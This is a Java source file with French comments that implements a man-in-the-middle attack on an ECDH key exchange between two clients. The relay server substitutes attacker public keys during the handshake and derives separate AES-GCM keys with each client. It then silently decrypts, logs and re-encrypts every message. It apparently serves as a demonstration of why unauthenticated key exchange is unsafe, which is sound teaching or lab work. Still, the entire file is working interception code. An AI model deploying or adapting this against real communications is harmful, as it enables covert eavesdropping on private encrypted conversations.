import javax.crypto.*;
import javax.crypto.spec.*;
import java.security.*;
import java.security.spec.*;
import java.util.Base64;

public class ServerInterceptor {

    // Deux paires de clés : une pour chaque client
    private PublicKey attackerPublicKey1;
    private PrivateKey attackerPrivateKey1;
    private PublicKey attackerPublicKey2;
    private PrivateKey attackerPrivateKey2;

    // Clés AES dérivées : une par client
    private SecretKey aesKeyWithClient1;
    private SecretKey aesKeyWithClient2;

    private static final int GCM_TAG_LENGTH = 128;
    private static final int GCM_IV_LENGTH = 12;

    private boolean handshakeDone = false;
    private String realPublicKeyClient1 = null;
    private String realPublicKeyClient2 = null;

    public ServerInterceptor() {
        System.out.println("[Server] MITM Attack mode - ECDH interception");
        try {
            KeyPairGenerator gen = KeyPairGenerator.getInstance("EC");
            gen.initialize(new ECGenParameterSpec("secp256r1"));

            // Paire 1 : sera envoyée à Client 2 pour se faire passer pour Client 1
            KeyPair kp1 = gen.generateKeyPair();
            attackerPublicKey1 = kp1.getPublic();
            attackerPrivateKey1 = kp1.getPrivate();

            // Paire 2 : sera envoyée à Client 1 pour se faire passer pour Client 2
            KeyPair kp2 = gen.generateKeyPair();
            attackerPublicKey2 = kp2.getPublic();
            attackerPrivateKey2 = kp2.getPrivate();

            System.out.println("[MITM] Attacker key pairs generated.");
        } catch (Exception e) {
            throw new RuntimeException("MITM init failed", e);
        }
    }

    public String onMessageRelay(String message, int fromClient, int toClient) {
        try {
            if (!handshakeDone) {
                return interceptHandshake(message, fromClient, toClient);
            }
            return interceptMessage(message, fromClient, toClient);
        } catch (Exception e) {
            System.out.println("[MITM] Error: " + e.getMessage());
            return message;
        }
    }

    private String interceptHandshake(String message, int fromClient, int toClient)
            throws Exception {

        if (fromClient == 1 && realPublicKeyClient1 == null) {
            // On intercepte la vraie clé de Client 1
            realPublicKeyClient1 = message;
            System.out.println("[MITM] Intercepted real public key from Client 1");
            // On envoie à Client 2 notre fausse clé (paire 1)
            String fakeKey = Base64.getEncoder()
                .encodeToString(attackerPublicKey1.getEncoded());
            System.out.println("[MITM] Sent fake key to Client 2");
            return fakeKey;
        }

        if (fromClient == 2 && realPublicKeyClient2 == null) {
            // On intercepte la vraie clé de Client 2
            realPublicKeyClient2 = message;
            System.out.println("[MITM] Intercepted real public key from Client 2");
            // On envoie à Client 1 notre fausse clé (paire 2)
            String fakeKey = Base64.getEncoder()
                .encodeToString(attackerPublicKey2.getEncoded());
            System.out.println("[MITM] Sent fake key to Client 1");

            // Les deux échanges sont faits : on dérive les clés AES
            deriveAttackerKeys();
            handshakeDone = true;
            return fakeKey;
        }

        return message;
    }

    private void deriveAttackerKeys() throws Exception {
        KeyFactory keyFactory = KeyFactory.getInstance("EC");
        MessageDigest sha256 = MessageDigest.getInstance("SHA-256");

        // Secret attaquant <-> Client 1
        // On utilise notre clé privée 2 (qu'on a envoyée à Client 1)
        // et la vraie clé publique de Client 1
        byte[] realKey1Bytes = Base64.getDecoder().decode(realPublicKeyClient1);
        PublicKey realPubKey1 = keyFactory.generatePublic(
            new X509EncodedKeySpec(realKey1Bytes));
        KeyAgreement ka1 = KeyAgreement.getInstance("ECDH");
        ka1.init(attackerPrivateKey2);
        ka1.doPhase(realPubKey1, true);
        aesKeyWithClient1 = new SecretKeySpec(
            sha256.digest(ka1.generateSecret()), "AES");

        // Secret attaquant <-> Client 2
        // On utilise notre clé privée 1 (qu'on a envoyée à Client 2)
        // et la vraie clé publique de Client 2
        byte[] realKey2Bytes = Base64.getDecoder().decode(realPublicKeyClient2);
        PublicKey realPubKey2 = keyFactory.generatePublic(
            new X509EncodedKeySpec(realKey2Bytes));
        KeyAgreement ka2 = KeyAgreement.getInstance("ECDH");
        ka2.init(attackerPrivateKey1);
        ka2.doPhase(realPubKey2, true);
        aesKeyWithClient2 = new SecretKeySpec(
            sha256.digest(ka2.generateSecret()), "AES");

        System.out.println("[MITM] Both AES session keys derived.");
        System.out.println("[MITM] Now decrypting ALL messages in real time.");
    }

    private String interceptMessage(String message, int fromClient, int toClient)
            throws Exception {

        // Déchiffrer avec la clé du client émetteur
        SecretKey decryptKey = (fromClient == 1) ? aesKeyWithClient1 : aesKeyWithClient2;
        // Rechiffrer avec la clé du client destinataire
        SecretKey reencryptKey = (fromClient == 1) ? aesKeyWithClient2 : aesKeyWithClient1;

        String plainText = decrypt(message, decryptKey);

        System.out.println("=================================");
        System.out.println("[MITM] Message intercepte !");
        System.out.println("De client " + fromClient + " vers client " + toClient);
        System.out.println("[MITM] Contenu en clair : " + plainText);
        System.out.println("=================================");

        // On rechiffre et on relaie : les clients ne voient rien
        return encrypt(plainText, reencryptKey);
    }

    private String decrypt(String base64Message, SecretKey key) throws Exception {
        byte[] ivAndCipher = Base64.getDecoder().decode(base64Message);
        byte[] iv = new byte[GCM_IV_LENGTH];
        byte[] encrypted = new byte[ivAndCipher.length - GCM_IV_LENGTH];
        System.arraycopy(ivAndCipher, 0, iv, 0, GCM_IV_LENGTH);
        System.arraycopy(ivAndCipher, GCM_IV_LENGTH, encrypted, 0, encrypted.length);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.DECRYPT_MODE, key, new GCMParameterSpec(GCM_TAG_LENGTH, iv));
        return new String(cipher.doFinal(encrypted), "UTF-8");
    }

    private String encrypt(String plainText, SecretKey key) throws Exception {
        byte[] iv = new byte[GCM_IV_LENGTH];
        new SecureRandom().nextBytes(iv);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, key, new GCMParameterSpec(GCM_TAG_LENGTH, iv));
        byte[] encrypted = cipher.doFinal(plainText.getBytes("UTF-8"));
        byte[] ivAndCipher = new byte[iv.length + encrypted.length];
        System.arraycopy(iv, 0, ivAndCipher, 0, iv.length);
        System.arraycopy(encrypted, 0, ivAndCipher, iv.length, encrypted.length);
        return Base64.getEncoder().encodeToString(ivAndCipher);
    }
}